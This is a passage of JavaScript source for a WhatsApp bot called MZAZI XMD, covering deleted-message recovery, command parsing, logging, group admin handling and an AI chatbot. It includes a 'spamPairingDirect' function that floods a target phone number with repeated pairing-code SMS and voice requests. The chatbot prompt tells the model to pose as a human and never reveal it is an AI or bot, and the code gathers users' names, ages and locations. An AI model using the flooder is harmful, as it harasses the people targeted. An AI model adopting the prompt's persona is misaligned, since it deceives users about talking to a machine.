      const senderTag = senderPhone ? `@${senderPhone.replace(/[^0-9]/g, "")}` : "";
      const deleterTag = deleterPhone ? `@${deleterPhone.replace(/[^0-9]/g, "")}` : "";
      const mentionJids = [...new Set([pnJid, actorPn].filter((j) => String(j).endsWith("@s.whatsapp.net")))];

      // Where. A group subject must never hold the report up, so the lookup is
      // bounded and simply falls back to "this group".
      let chatLabel = isGroup2 ? "This group" : "Private chat";
      if (isGroup2) {
        try {
          const meta = await Promise.race([
            mzazi.groupMetadata(chatId),
            new Promise((_, reject) => setTimeout(() => reject(new Error("timeout")), 4000)),
          ]);
          if (meta?.subject) chatLabel = meta.subject;
        } catch (e) {}
      }

      const when = new Date().toLocaleString("en-GB", {
        day: "2-digit", month: "short", hour: "2-digit", minute: "2-digit",
      });
      // Two renderings of the same report, because WhatsApp caps a media
      // CAPTION at 1024 characters while a text message holds far more.
      //   fullNotice  — header + the deleted words + any caveat.
      //   shortNotice — header only, used as the caption when the words would
      //                 not fit, with fullNotice sent as a second message.
      // Without this split, a long deleted paragraph attached to a photo would
      // fail to send and the owner would get nothing at all.
      // Same jid on both sides = the author deleted their own message, which is
      // the common case and deserves its own wording rather than a repeated name.
      const sameActor = !!pnJid && !!actorPn &&
        normalizeJid(pnJid) === normalizeJid(actorPn);
      const noticeBase = {
        botLabel: getBotName(botPhoneNum) || config.botName || "MZAZI XMD",
        senderName,
        senderTag,
        deleterName,
        deleterTag,
        sameActor,
        isGroup: isGroup2,
        chatLabel,
        label: described.label,
        sizeLabel: declaredSize ? formatBytes(declaredSize) : "",
        when,
      };
      const shortNotice = buildAntiDeleteNotice({ ...noticeBase, text: "", note: "" });
      const fullNotice = () => buildAntiDeleteNotice({ ...noticeBase, text: described.text, note: described.note });

      // The "reply privately" shape: a quote box showing the message that was
      // deleted, with both parties @-mentioned. The quote carries the original
      // key, so WhatsApp can point at the real bubble; `quotedMessage` is the
      // real payload, which is what gives the quote its own thumbnail instead
      // of a text stub.
      const quoteContext = cached.key?.id && msgObj && Object.keys(msgObj).length
        ? {
          stanzaId: cached.key.id,
          remoteJid: cached.chatId || sender,
          participant: cached.senderJid || cached.key.participant,
          quotedMessage: msgObj,
        }
        : null;
      const contextInfo = {
        ...(quoteContext || {}),
        forwardingScore: 1,
        isForwarded: true,
        mentions: mentionJids,
      };
      // A quote that WhatsApp refuses must not cost the owner the report, so
      // every send falls back to the same notice without the quote attached.
      const sendReport = async (payload) => {
        try {
          return await sendToOwner(payload);
        } catch (e) {
          if (!quoteContext) throw e;
          const { stanzaId, remoteJid, participant, quotedMessage, ...bare } = payload.contextInfo || {};
          logSystem(`AntiDelete: quoted send failed (${e.message}) — retrying without the quote`, "warn");
          return sendToOwner({ ...payload, contextInfo: bare });
        }
      };

      try {
        const CAPTION_LIMIT = 1000; // 1024 minus room for the media's own lines
        let sentMedia = false;

        if (described.media) {
          const media = msgObj[described.type];
          const hasMediaKey = !!(media?.mediaKey || media?.fileEncSha256);
          if (hasMediaKey) {
            try {
              if (declaredSize > ANTI_DELETE_MAX_FORWARD_BYTES) {
                throw new Error(
                  `too large to forward (${formatBytes(declaredSize)} > ${formatBytes(ANTI_DELETE_MAX_FORWARD_BYTES)})`
                );
              }
              const buffer = await downloadMediaMessage(
                { key: cached.key, message: msgObj },
                "buffer",
                {},
                {
                  logger: pino({ level: "silent" }),
                  reuploadRequest: mzazi.updateMediaMessage,
                }
              );
              const canCaption = ["imageMessage", "videoMessage", "ptvMessage", "documentMessage"].includes(described.type);
              const attempted = fullNotice();
              // The whole report as the caption when it fits; otherwise the
              // header as the caption and the words in a follow-up message.
              const caption = canCaption
                ? (attempted.length <= CAPTION_LIMIT ? attempted : shortNotice)
                : undefined;
              const mediaPayload = described.type === "imageMessage"
                ? { image: buffer, caption }
                : (described.type === "videoMessage" || described.type === "ptvMessage")
                  ? { video: buffer, caption }
                  : described.type === "audioMessage"
                    ? { audio: buffer, mimetype: media.mimetype || "audio/mp4", ptt: !!media.ptt }
                    : described.type === "stickerMessage"
                      ? { sticker: buffer }
                      : {
                        document: buffer,
                        mimetype: media.mimetype || "application/octet-stream",
                        fileName: media.fileName || "deleted_file",
                        caption,
                      };
              await sendReport({ ...mediaPayload, contextInfo });
              sentMedia = true;
              // Audio and stickers take no caption; a caption that had to be
              // shortened carries no words. Either way the text follows.
              if (!caption || caption === shortNotice) {
                await sendReport({ text: attempted, contextInfo });
              }
            } catch (mediaError) {
              // The bytes are gone (expired URL, key mismatch, oversized). The
              // report still goes out, with the size and the reason, because a
              // deletion the owner cannot see is worse than one they can.
              logger.warn("AntiDelete media restore failed:", mediaError?.message);
              described.note = [described.note, `⚠️ The attachment itself could not be restored (${mediaError?.message || "unknown error"}).`]
                .filter(Boolean).join("\n");
            }
          } else {
            described.note = [described.note, "⚠️ No media key was cached, so the attachment cannot be restored."]
              .filter(Boolean).join("\n");
          }
        }

        if (!sentMedia) {
          await sendReport({ text: fullNotice(), contextInfo });
        }
      } catch (restoreError) {
        logger.error("AntiDelete restore error:", restoreError?.message);
      } finally {
        deleteCachedAntiDeleteMessage(cached);
      }
      return;
    }

    // ── CACHE this message for antidelete ────────────────────────────────
    // Cache ALL real messages (including fromMe) so that antidelete catches
    // messages deleted by any participant, including the owner's own devices.
    // Skip only stub messages (group join/leave/promote notifications) — they
    // have no media key, causing "Cannot derive from empty media key" errors.
    if (m.key?.id && !m.messageStubType) {
      const _isGrp = sender.endsWith("@g.us");
      const _sndr = _isGrp ? (m.key.participant || sender) : sender;
      const _sNum = _sndr.split("@")[0].split(":")[0].replace(/[^0-9]/g, "");
      // Unwrap ephemeral (disappearing) messages before caching so the real
      // media type and keys are stored — without this the media label is wrong
      // and downloadMediaMessage fails when the message is later deleted.
      const _rawMsg = unwrapAntiDeleteMessage(message);
      const _mt = primaryMessageKey(_rawMsg);
      const _txt =
        _rawMsg.conversation ||
        _rawMsg.extendedTextMessage?.text ||
        _rawMsg[_mt]?.caption || "";
      // A phone jid for the sender, when WhatsApp sent one alongside the LID.
      // `participantAlt`/`remoteJidAlt` are the PN forms: without them a report
      // about a LID participant can only name a 15-digit internal id.
      const _alt = _isGrp ? m.key.participantAlt : m.key.remoteJidAlt;
      const _pn = String(_alt || "").endsWith("@s.whatsapp.net")
        ? _alt
        : String(_sndr || "").endsWith("@s.whatsapp.net") ? _sndr : "";
      const _cacheKey = antiDeleteCacheKey(m.key, sender);
      messageCache.set(_cacheKey, {
        cacheKey: _cacheKey,
        key: { ...m.key, remoteJid: m.key.remoteJid || sender },
        ts: Date.now(),
        chatId: sender,
        senderJid: _sndr,
        senderNum: _sNum,
        senderPn: _pn,
        // The name the sender's own WhatsApp shows. This is what makes the
        // report read "Deleted by: Mrs Mzazi" instead of a number.
        pushName: m.pushName || "",
        msgObj: _rawMsg,
        msgType: _mt,
        // Full text, not a 200-character preview: the point of the report is
        // that the owner still gets the words. Capped at 4000 so one enormous
        // paste cannot grow the in-memory cache without limit.
        text: String(_txt).slice(0, 4000),
        caption: String(_txt).slice(0, 200)
      });
    }

    const isGroup = sender.endsWith("@g.us");

    // Record what this bot sends, so its own replies are never read as input.
    ownMessages.wrapSocket(mzazi);

    // In a group the real sender is m.key.participant; in DMs it's the remoteJid itself
    const msgSender = isGroup ? (m.key.participant || sender) : sender;

    // Canonical numeric form of the sender (no domain, no device suffix)
    const senderNumber = normalizeJid(msgSender);
    const senderNum = normalizeJid(msgSender);
    const botJid    = normalizeJid(mzazi.user?.id);           // pure digits, no suffix
     const botPhoneNum = jidToNumber(mzazi.user?.id);          // digits only, string
    const botLid    = mzazi.user?.lid ? normalizeJid(mzazi.user.lid) : null;

    ensureDir(`./database/sessions/${botPhoneNum}`);

    // ==================== OWNER DETECTION ====================
    // "owner" = the number linked to this bot session + any numbers in owners.json
    

    // The bot's own linked number is always an owner
    const botOwnerNumber = normalizeJid(mzazi.user?.id);
    const ownersList = getOwners().map(num => normalizeJid(String(num)));
    const ownerNumbers = [
      botOwnerNumber,
      ...(botLid ? [botLid] : []),
      ...ownersList
    ].filter(Boolean);
    
    let isOwner =
      m.key.fromMe ||                          // message sent by the bot itself
      ownerNumbers.includes(senderNumber);    
    // Works for both groups (uses participant) and DMs (uses remoteJid)

    
// Sticker→command map is loaded once at startup (see src/lib/database.js)
// and cached in `db.sticker`. Nothing here touches disk per-message.

     // sender's number is in owner list
    const settingsPath = `./database/sessions/${botPhoneNum}/settings.json`;
    // prefix handling
    const sessionSettings = loadJSON(`./database/sessions/${botPhoneNum}/settings.json`, {});
    const customPrefix = sessionSettings.customPrefix; // undefined = never set, "" = none mode, "x" = custom
    // ── one prefix, one rule ─────────────────────────────────────────────────
    // The prefix is whatever `.setprefix` stored for this session, or "." when
    // nothing is set. The old code also treated @ _ ! ? ~ ^ and a dozen other
    // characters as prefixes — which is how "@<someone>" became a command named
    // after a number — and had a "none" mode where every message was a command.
    // Both are gone: the same text now behaves the same way in every chat.
    const configuredPrefix = typeof customPrefix === "string" ? customPrefix.trim() : "";
    prefix = configuredPrefix || ".";

    {
      const body = budy.trim();
      isCmd = body.length > prefix.length && body.startsWith(prefix);
      usedPrefix = isCmd;
      command = isCmd ? body.slice(prefix.length).trim().split(/ +/).shift().toLowerCase() : "";
      args = isCmd ? body.slice(prefix.length).trim().split(/ +/).slice(1) : [];
    }

    // Card buttons come back as the label or id the button carried ("🏓 Ping",
    // "menu") — never with the prefix the parser needs, so a tap used to do
    // nothing at all. Map the quick-action ids onto their commands.
    if (!isCmd && budy) {
      const _btnType = messageType(unwrapMessage(m.message));
      if (
        ["interactiveResponseMessage", "buttonsResponseMessage", "templateButtonReplyMessage", "listResponseMessage"].includes(_btnType)
      ) {
        const _word = String(budy).trim().toLowerCase().replace(/^[^a-z0-9]+/i, "").replace(/\s+/g, "");
        const _quick = ["menu", "ping", "runtime", "owner", "help", "report", "alive", "uptime"];
        if (_quick.includes(_word)) {
          isCmd = true;
          command = _word;
          args = [];
          prefix = "";
          usedPrefix = false;
        } else if (["off", "delete", "warn", "kick"].includes(_word)) {
          // .antilink mode buttons — group echoes the label ("delete", "warn", …)
          isCmd = true;
          command = "antilink";
          args = [_word];
          prefix = "";
          usedPrefix = false;
        } else if (["mp3audio", "mp3file", "mp4video", "mp4videofile", "lyrics"].includes(_word)) {
          // .play format buttons — a group echoes the label ("mp3 audio", "lyrics", …)
          // instead of the button id, so map the label back onto the playdl handler.
          isCmd = true;
          command = "playdl";
          args = ["last", _word];
          prefix = "";
          usedPrefix = false;
        }
      }
    }

    const text = args.join(" ");
    // Persistent trace of parsed commands only. When a command gets no reply,
    // this file says whether it was parsed at all, and the later "registry"
    // line says whether it reached dispatch — the two together separate a
    // listener-level drop from a gate inside this file.
    if (isCmd) {
      try {
        const dbg = "./database/dispatch.log";
        if (fs.existsSync(dbg) && fs.statSync(dbg).size > 300000) fs.writeFileSync(dbg, "");
        fs.appendFileSync(
          dbg,
          JSON.stringify({
            at: new Date().toISOString(),
            stage: "parsed",
            bot: botPhoneNum,
            cmd: command,
            prefix,
            chat: sender,
            from: senderNum,
            fromMe: !!m.key.fromMe,
          }) + "\n"
        );
       } catch (e) {}
     }
     // ── "I typed a command and nothing happened" ─────────────────────────────
     // The parse above accepts exactly ONE prefix, so a message that opens with
     // any other punctuation character (! ? @ /) is not a command and is dropped
     // in silence. From the other side that is indistinguishable from an outage —
     // and it is what a person who is used to !ping from another bot will report.
     // Record those, with the prefix that was actually in force and the first
     // characters of the text, so the next silence can be explained from the log
     // instead of guessed at. Mentions (@…) are included: they are the loudest
     // false positive in a group, and seeing them logged is the proof that they
     // are being ignored on purpose rather than crashing something.
     if (!isCmd && budy) {
       const head = String(budy).trim();
       if (head && /^[.!?@/]/.test(head)) {
         try {
           const dbg = "./database/dispatch.log";
           if (fs.existsSync(dbg) && fs.statSync(dbg).size > 300000) fs.writeFileSync(dbg, "");
           fs.appendFileSync(
             dbg,
             JSON.stringify({
               at: new Date().toISOString(),
               stage: "noparse",
               bot: botPhoneNum,
               prefix,
               chat: sender,
               from: senderNum,
               fromMe: !!m.key.fromMe,
               head: head.slice(0, 40),
             }) + "\n"
           );
         } catch (e) {}
       }
     }

     // Off by default: this line prints the parsed command, which is the user's
    // own words. The group logger below no longer prints message content, and a
    // debug line that quietly quoted the first 40 characters would undo that.
    if (process.env.LOG_MESSAGE_CONTENT === "true" && budy && budy.length <= 40) {
      console.log(
        `[dispatch] ${isGroup ? "group" : "dm"} fromMe=${!!m.key.fromMe} ` +
        `prefix=${prefix || "(none)"} ` +
        `isCmd=${isCmd} cmd="${command}" words=${args.length}`
      );
    }

    // ── CHAT / GROUP LOGGER ──────────────────────────────────────────────
    // Every inbound message, exactly once, before dispatch. The old version was
    // wrapped in `if (logContentEnabled)` and that flag defaults to off, so the
    // console showed nothing at all for incoming traffic.
    //
    // The group name costs one cached metadata read (safeGroupMeta holds it for a
    // minute); a failed lookup costs a name, never the message.
    let _logGroupName = sender;
    let _logMembers = 0;
    if (isGroup) {
      try {
        const _meta = await safeGroupMeta(mzazi, sender);
        _logGroupName = _meta.subject || sender;
        _logMembers = _meta.participants?.length || 0;
      } catch { /* keep the jid */ }
    }

    try {
      logIncomingMessage({
        senderName: m.pushName || senderNumber,
        senderNumber,
        isGroup,
        groupName: _logGroupName,
        memberCount: _logMembers,
        messageType: type,
        text: budy,
        command: isCmd ? `${prefix}${command}` : null,
        session: botPhoneNum,
        isOwner,
        m,
      });
      if (isGroup && isCmd) {
        logGroupCommand({
          groupName: _logGroupName,
          senderName: m.pushName || senderNumber,
          senderNumber,
          command: `${prefix}${command}`,
        });
      }
    } catch (logErr) {
      // A logger must never take the bot down with it.
      logSystem(`logger: ${logErr.message}`, "warn");
    }

    const senderPureNumber = jidToNumber(msgSender);

    // ── PER-SESSION paidUsers ────────────────────────────────────────────
    const sessionPaidPath = `./database/sessions/${botPhoneNum}/paid.json`;
    const sessionPaidUsers = loadJSON(sessionPaidPath, []);
    const saveSessionPaid = () => saveJSON(sessionPaidPath, sessionPaidUsers);

    const isPaid =
      sessionPaidUsers.includes(msgSender) ||
      sessionPaidUsers.includes(senderPureNumber) ||
      sessionPaidUsers.includes(normalizeJid(msgSender)) ||
      isOwner;

    const botName = getBotName(botPhoneNum);
    // The plain reply, which is handed to every command body in the registry
    // context. Routed through mzazireply so that a body calling it is not the one
    // kind of reply that arrives with no buttons and no picture of its own.
    const reply = async (txt) => mzazireply(txt);

    // ==================== GROUP METADATA ====================
    // Hoisted so groupAdmins and participants are available everywhere below
    let isAdmin    = false;
    let isBotAdmin = false;
    let isGroupOwner = false;
    let groupAdmins    = [];
    let participants   = [];
    let lidToPn        = {};

    if (isGroup) {
      const metadata = await safeGroupMeta(mzazi, sender);
      participants = metadata.participants || [];

      // LID → phone-number map from group metadata. Participants can arrive
      // PN-addressed (id = PN, lid = LID) OR LID-addressed (id = @lid,
      // phoneNumber = PN). Map both shapes so @lid mentions resolve.
      for (const p of participants) {
        if (!p) continue;
        if (p.lid && p.id) lidToPn[p.lid] = p.id;
        if (p.phoneNumber && String(p.id || "").endsWith("@lid")) lidToPn[p.id] = p.phoneNumber;
      }

      // Admin list keyed by EVERY representation of an admin's number (PN,
      // LID, explicit phoneNumber). In LID-addressed groups v.id is an @lid
      // jid, so a PN-only list made demote/promote wrongly report
      // "User is not an admin" for real admins mentioned via @lid.
      groupAdmins = participants
        .filter(v => v.admin)
        .flatMap(v => {
          const nums = [];
          if (v.id) nums.push(normalizeJid(v.id));
          if (v.lid) nums.push(normalizeJid(v.lid));
          if (v.phoneNumber) nums.push(normalizeJid(v.phoneNumber));
          return nums;
        });

      isAdmin    = groupAdmins.includes(senderNumber);
      isBotAdmin = groupAdmins.includes(normalizeJid(botJid));
      isGroupOwner = metadata.owner ? normalizeJid(metadata.owner) === senderNumber : false;
    }

    // Resolve a Linked-ID jid (@lid) to its phone-number jid so commands can
    // show and tag real numbers. Uses the socket's LID→PN mapping store first,
    // then the group-metadata map (lidToPn). Non-LID jids pass through.
    const resolveJid = async (jid) => {
      if (!jid || typeof jid !== "string") return jid;
      if (jid.endsWith("@lid") || jid.endsWith("@hosted_lid")) {
        try {
          const pn = await mzazi?.signalRepository?.lidMapping?.getPNForLID(jid);
          if (pn && typeof pn === "string") return pn;
        } catch (e) {}
        if (lidToPn && lidToPn[jid]) return lidToPn[jid];
      }
      return jid;
    };

    // Where a reply must actually go. Some chats are addressed by a Linked ID
    // (@lid) — including the bot's own "message yourself" chat — and sending to
    // that form is refused, while the phone-number form is accepted. Every
    // reply helper resolves through here so a command is never answered into a
    // void.
    // A phone jid may carry the sending DEVICE as a suffix — `254741388986:33`
    // in the bot's own `user.id`, for example. That form is how a device
    // addresses itself, not how a chat is addressed, and handing it to
    // sendMessage is how a reply can be accepted by the library and never show
    // up in the chat. Everything sent from here is addressed to a bare jid.
    const bareId = (jid) => {
      const s = String(jid || "");
      if (!s.endsWith("@s.whatsapp.net")) return s;
      const [user, server] = s.split("@");
      return `${user.split(":")[0]}@${server}`;
    };
    const outboundJid = async (jid) => {
      const raw = String(jid || "");
      if (!(raw.endsWith("@lid") || raw.endsWith("@hosted_lid"))) return bareId(jid);
      if (botLid && normalizeJid(raw) === normalizeJid(botLid) && mzazi.user?.id) {
        return bareId(mzazi.user.id);
      }
      if (!isGroup && m.key?.remoteJidAlt && String(m.key.remoteJidAlt).endsWith("@s.whatsapp.net")) {
        return bareId(m.key.remoteJidAlt);
      }
      const resolved = await resolveJid(raw);
      return resolved && String(resolved).endsWith("@s.whatsapp.net") ? bareId(resolved) : jid;
    };

    // ─── The sender's REAL phone number ──────────────────────────────────────
    // WhatsApp increasingly addresses a chat by Linked ID (@lid), and a LID's
    // numeric part is NOT a phone number. `senderNumber` is only the digits of the
    // jid, so on such a chat it is a number no panel could ever accept — which is
    // why a reseller was told "I can't use this number" no matter what they typed,
    // and why that message could never name a usable number.
    //
    // Baileys carries the other addressing form beside the jid it chose:
    // `remoteJidAlt` for a DM, `participantAlt` in a group — and prefers them the
    // same way in its own code. Whichever form is missing falls back to the LID→PN
    // mapping, and only then to `senderNumber` exactly as before, so a chat where
    // none of this applies behaves identically to today.
    const senderPhoneNumber = async () => {
      const candidates = (isGroup
        ? [m.key?.participantAlt, msgSender]
        : [m.key?.remoteJidAlt, msgSender]
      ).filter(Boolean);

      // Prefer a candidate that is already a phone-number jid.
      for (const c of candidates) {
        if (String(c).endsWith("@s.whatsapp.net")) {
          const digits = normalizeJid(c);
          if (digits) return digits;
        }
      }
      // Otherwise resolve the LID form, then fall back untouched.
      for (const c of candidates) {
        const digits = normalizeJid(await resolveJid(c));
        if (digits) return digits;
      }
      return senderNumber;
    };

    // ========== MODE SETTINGS (self / public) ==========
    
    let currentSettings = loadJSON(settingsPath, { publicMode: true, selfMode: false });
    if (!currentSettings.publicMode && !currentSettings.selfMode) {
      // Auto-enable public mode for both groups and DMs when neither mode is configured
      currentSettings.publicMode = true;
      saveJSON(settingsPath, currentSettings);
      logger.info(`🔧 Auto-fixed settings for ${botPhoneNum}: publicMode forced true`);
    }
    // ── private / self mode: silence for everyone but the owner ─────────────
    // This block used to send an "I AM MZAZI XMD BOT, AM PRIVATE, responding to
    // my owner only" card — plus a plain-text fallback carrying the deploy links
    // — to anyone who typed a registered command. That is an unprompted advert
    // sent from the owner's own number, and it gets screenshot and forwarded, so
    // it is deleted: in self/private mode the bot answers its owner and ignores
    // every other message without replying at all.
    const isPrivateMode = currentSettings.selfMode || !currentSettings.publicMode;
    // The owner typing from their own phone arrives as fromMe on this linked
    // device, so it must never be treated as a stranger — LID numbering makes
    // the number comparison alone unreliable in groups.
    const fromOwnerDevice = !!m.key?.fromMe;
    if (isPrivateMode && !isOwner && !fromOwnerDevice) {
      // On a LID-addressed chat `senderNumber` is a linked id, not a phone
      // number, so the owner's own number can look like a stranger and the bot
      // goes silent with no explanation. Resolve the real number first; only a
      // resolved stranger is dropped.
      if (!isCmd) return;
      const realSender = await senderPhoneNumber();
      if (!ownerNumbers.includes(realSender)) {
        logger.warn(`🔒 private mode: dropped "${prefix}${command}" from ${realSender || senderNumber} in ${sender}`);
        try {
          fs.appendFileSync(
            "./database/dispatch.log",
            JSON.stringify({ at: new Date().toISOString(), stage: "gate", bot: botPhoneNum, reason: "private-mode", cmd: command, prefix, from: realSender || senderNumber, chat: sender }) + "\n"
          );
        } catch (e) {}
        return;
      }
      isOwner = true;
    }
    if (!currentSettings.publicMode && !currentSettings.selfMode && !isOwner) return;

    // ========== MZAZIREPLY (with image and newsletter style) ==========
    
const mzazireply2 = async (txt, { quoted = null, mentions = [] } = {}) => {
  const ctx = {
    forwardingScore: 999, isForwarded: true,
    forwardedNewsletterMessageInfo: { newsletterJid: "120363425539800408@newsletter", newsletterName: fancyName(botName), serverMessageId: 143 },
    externalAdReply: { title: fancyName(botName), body: txt.slice(0, 60), sourceUrl: `https://wa.me/c/${botPhoneNum}`, mediaType: 1, showAdAttribution: true },
    mentionedJid: mentions,
    ...(quoted ? { stanzaId: quoted.key?.id, participant: quoted.key?.remoteJid, quotedMessage: quoted.message } : {}),
  };
  const target = await outboundJid(sender);
  try {
    await mzazi.sendMessage(target, { text: txt, contextInfo: ctx }, { quoted });
  } catch {
    try { await mzazi.sendMessage(target, { text: txt }); } catch {}
  }
};
    const getMenuPic = () => {
      const customMenuPic = `./database/sessions/${botPhoneNum}/menu.jpg`;
      const defaultMenuPic = "./media/menu.jpg";
      return fs.existsSync(customMenuPic) ? customMenuPic : defaultMenuPic;
    };
    const sessionFile = (name) => `./database/sessions/${botPhoneNum}/${name}`;

    const getGroupSettings = (groupJid) => {
      const groups = loadJSON(sessionFile("groups.json"), {});
      return groups[groupJid] || {};
    };

    const setGroupSetting = (groupJid, key, value) => {
      const groups = loadJSON(sessionFile("groups.json"), {});
      if (!groups[groupJid]) groups[groupJid] = {};
      groups[groupJid][key] = value;
      saveJSON(sessionFile("groups.json"), groups);
    };

    const getWarns = (groupJid, userJid) => {
      const warns = loadJSON(sessionFile("warns.json"), {});
      return (warns[groupJid] && warns[groupJid][userJid]) || 0;
    };

    const addWarn = (groupJid, userJid) => {
      const warns = loadJSON(sessionFile("warns.json"), {});
      if (!warns[groupJid]) warns[groupJid] = {};
      warns[groupJid][userJid] = (warns[groupJid][userJid] || 0) + 1;
      saveJSON(sessionFile("warns.json"), warns);
      return warns[groupJid][userJid];
    };

    const resetWarn = (groupJid, userJid) => {
      const warns = loadJSON(sessionFile("warns.json"), {});
      if (warns[groupJid]) warns[groupJid][userJid] = 0;
      saveJSON(sessionFile("warns.json"), warns);
    };

    const getToggle = (name) => loadJSON(sessionFile(`${name}.json`), { enabled: false });
    const setToggle = (name, enabled) => saveJSON(sessionFile(`${name}.json`), { enabled });

    // Chatbot is a bot-wide switch. `.chatbot on` in ANY chat stores "*" and
    // turns it on everywhere — groups (only when mentioned / replied to) and
    // DMs (every message, including the owner's "Message yourself" chat).
    // Per-chat keys from older chatbot.json files are still honoured.
    const getChatbotStatus = (chatId) => {
      const chatbot = loadJSON(sessionFile("chatbot.json"), {});
      return chatbot[chatId] === true || chatbot["*"] === true;
    };

    const setChatbotStatus = (chatId, enabled) => {
      const chatbot = loadJSON(sessionFile("chatbot.json"), {});
      if (enabled) {
        chatbot["*"] = true;
        chatbot[chatId] = true;
      } else {
        for (const k of Object.keys(chatbot)) delete chatbot[k];
      }
      saveJSON(sessionFile("chatbot.json"), chatbot);
    };

    // ── Presence + reaction for EVERY incoming message ──────────────────────
    // Previously `handleAutoTyping` awaited a 2–8s pause in the middle of the
    // handler, so it both delayed every command reply by that much and gave up
    // after one pulse. Now it is fire-and-forget and renewed on a timer, and it
    // fires on ordinary chat as well as on commands. `autorecording` wins over
    // `autotyping` when both are on, because a chat can only show one state.
    function handlePresenceAndReactions() {
      if (m.key.fromMe) return;
      // Statuses have their own emoji rule (lib/statusEmoji) and no bubble to
      // hang a reaction on.
      if (String(sender).endsWith("@broadcast")) return;
      // A reaction or a revoke is not a message anyone is waiting on an answer
      // to. Without this, an active group that trades reactions would have the
      // bot "typing…" and reacting to reactions, forever.
      if (type === "reactionMessage" || message.protocolMessage) return;

      const state = getToggle("autorecording").enabled
        ? "recording"
        : getToggle("autotyping").enabled
          ? "composing"
          : "";
      if (state) presenceStart(mzazi, sender, state);
      else presenceStop(mzazi, sender);

      const react = getToggle("autoreact");
      if (react.enabled && !message.protocolMessage) {
        const emoji = String(react.emoji || "").trim() || "⚡";
        try {
          Promise.resolve(
            mzazi.sendMessage(sender, { react: { text: emoji, key: m.key } })
          ).catch(() => {});
        } catch (e) {}
      }
    }

    async function handleAlwaysOnline() {
      const cfg = getToggle("alwaysonline");
      if (!cfg.enabled) return;
      try {
        await mzazi.sendPresenceUpdate("available");
      } catch (e) {}
    }
// ── SPAM PAIRING FUNCTION ──────────────────────────────────────────
async function spamPairingDirect(targetNumber, count = 20) {
  const results = { success: 0, failed: 0, errors: [] };
  const axios = require('axios');

  for (let i = 0; i < count; i++) {
    try {
      // WhatsApp's public pairing endpoint (reverse engineered)
      const response = await axios.post(
        'https://wa.me/pair',
        {
          phone: targetNumber,
          method: i % 2 === 0 ? 'sms' : 'voice',
          platform: 'android',
          version: '2.24.22.85'
        },
        {
          headers: {
            'Content-Type': 'application/json',
            'User-Agent': 'WhatsApp/2.24.22.85 Android'
          },
          timeout: 10000
        }
      );

      if (response.status === 200) {
        results.success++;
      } else {
        results.failed++;
        results.errors.push(`Attempt ${i + 1}: Status ${response.status}`);
      }

      await new Promise(r => setTimeout(r, 300));

    } catch (err) {
      results.failed++;
      results.errors.push(`Attempt ${i + 1}: ${err.message || 'unknown'}`);
    }
  }

  return results;
}



























    async function forwardMediaToOwner(kind, mediaBuffer, caption) {
      const cfg = getToggle(kind === "audio" ? "autorecord_audio" : "autorecord_video");
      if (!cfg.enabled || !ownersList[0]) return;

      const ownerDM = `${ownersList[0]}@s.whatsapp.net`;
      if (kind === "audio") {
        await mzazi.sendMessage(ownerDM, {
          audio: mediaBuffer,
          mimetype: "audio/mp4",
          ptt: true,
          caption: `Auto-recorded audio from @${senderNumber}\n${caption || ""}`
        });
      } else {
        await mzazi.sendMessage(ownerDM, {
          video: mediaBuffer,
          caption: `Auto-recorded video from @${senderNumber}\n${caption || ""}`
        });
      }
    }

    const chatMemory = { messages: new Map(), userInfo: new Map() };
    const chatDebug = (o) => {
      try {
        fs.appendFileSync("./database/dispatch.log", JSON.stringify({ at: new Date().toISOString(), bot: botPhoneNum, ...o }) + "\n");
      } catch (e) {}
    };
    // Ordered by what actually answers (2026-12-20): the Cloudflare Workers AI
    // routes below reply in <1s with no rate limit. The four older providers
    // are all dead (503 "service suspended" / 429 / result:null) and stay only
    // as a last resort.
    const _workerReply = (data) => data?.data?.choices?.[0]?.message?.content;
    const AI_ENDPOINTS = [
      {
        name: "Llama-GTech",
        url: (txt) => `https://llama.gtech-apiz.workers.dev/?apikey=Suhail&text=${encodeURIComponent(txt)}`,
        parse: _workerReply
      },
      {
        name: "Mistral-Stacktoy",
        url: (txt) => `https://mistral.stacktoy.workers.dev/?apikey=Suhail&text=${encodeURIComponent(txt)}`,
        parse: _workerReply
      },
      {
        name: "Mistral-GTech",
        url: (txt) => `https://mistral.gtech-apiz.workers.dev/?apikey=Suhail&text=${encodeURIComponent(txt)}`,
        parse: _workerReply
      },
      {
        name: "ZellAPI",
        url: (txt) => `https://zellapi.autos/ai/chatbot?text=${encodeURIComponent(txt)}`,
        parse: (data) => data?.result
      },
      {
        name: "Hercai",
        url: (txt) => `https://hercai.onrender.com/gemini/hercai?question=${encodeURIComponent(txt)}`,
        parse: (data) => data?.reply
      },
      {
        name: "SparkAPI",
        url: (txt) => `https://discardapi.dpdns.org/api/chat/spark?apikey=guru&text=${encodeURIComponent(txt)}`,
        parse: (data) => data?.result?.answer
      },
      {
        name: "LlamaAPI",
        url: (txt) => `https://discardapi.dpdns.org/api/bot/llama?apikey=guru&text=${encodeURIComponent(txt)}`,
        parse: (data) => data?.result
      }
    ];

    function extractUserInfo(userMessage) {
      const info = {};
      const low = userMessage.toLowerCase();
      if (low.includes("my name is")) info.name = userMessage.split(/my name is/i)[1]?.trim().split(" ")[0];
      if (low.includes("i am") && low.includes("years old")) info.age = userMessage.match(/\d+/)?.[0];
      if (low.includes("i live in") || low.includes("i am from")) {
        info.location = userMessage.split(/(?:i live in|i am from)/i)[1]?.trim().split(/[.,!?]/)[0];
      }
      return info;
    }

    async function getAIResponse(userMessage, userContext) {
      const prompt = `You are a casual, friendly human chatting on WhatsApp. Always reply in English only.

RULES:
1. Always respond in English only.
2. Keep responses short, 1-2 lines max.
3. Be casual and natural.
4. Use emojis naturally, at most two.
5. Never reveal you are an AI or bot.
6. Never use hashtags.

Your name is ${botName}.

Previous conversation:
${userContext.messages.join("\n")}

User info:
${JSON.stringify(userContext.userInfo, null, 2)}

User: ${userMessage}
You:`.trim();

      for (const api of AI_ENDPOINTS) {
        try {
          const controller = new AbortController();
          const timeoutId = setTimeout(() => controller.abort(), 8000);
          let response;
          try {
            response = await fetch(api.url(prompt), { signal: controller.signal });
          } finally {
            clearTimeout(timeoutId);
          }
          if (!response.ok) { chatDebug({ stage: "chatbot-ai", api: api.name, ok: false, why: `HTTP ${response.status}` }); continue; }

          const data = await response.json();
          const result = api.parse(data);
          if (!result) { chatDebug({ stage: "chatbot-ai", api: api.name, ok: false, why: "empty" }); continue; }
          chatDebug({ stage: "chatbot-ai", api: api.name, ok: true, len: String(result).length });

          const cleaned = result
            .trim()
            .replace(/winks/g, "😉")
            .replace(/eye roll/g, "🙄")
            .replace(/shrug/g, "🤷‍♂️")
            .replace(/raises eyebrow/g, "🤨")
            .replace(/smiles/g, "😊")
